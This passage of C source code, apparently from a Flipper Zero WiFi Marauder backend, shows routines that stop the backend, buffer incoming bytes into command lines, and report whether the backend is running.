    m.worker = NULL;

    op_stop(false);
    wifi_hw_stop();

    furi_message_queue_free(m.cmd_queue);
    m.cmd_queue = NULL;
    furi_mutex_free(m.line_mutex);
    m.line_mutex = NULL;

    m.running = false;
    m.out_cb = NULL;
    m.out_ctx = NULL;
    FURI_LOG_I(TAG, "Native Marauder backend stopped");
}

void wifi_marauder_native_feed(const uint8_t* data, size_t len) {
    if(!m.running || !m.line_mutex) return;
    furi_mutex_acquire(m.line_mutex, FuriWaitForever);
    for(size_t i = 0; i < len; i++) {
        const char c = (char)data[i];
        if(c == '\n' || c == '\r') {
            if(m.line_len > 0) {
                m.line[m.line_len] = '\0';
                furi_message_queue_put(m.cmd_queue, m.line, 0);
                m.line_len = 0;
            }
        } else if(m.line_len < CMD_LINE_MAX - 1) {
            m.line[m.line_len++] = c;
        }
    }
    furi_mutex_release(m.line_mutex);
}

bool wifi_marauder_native_is_running(void) {
    return m.running;
}
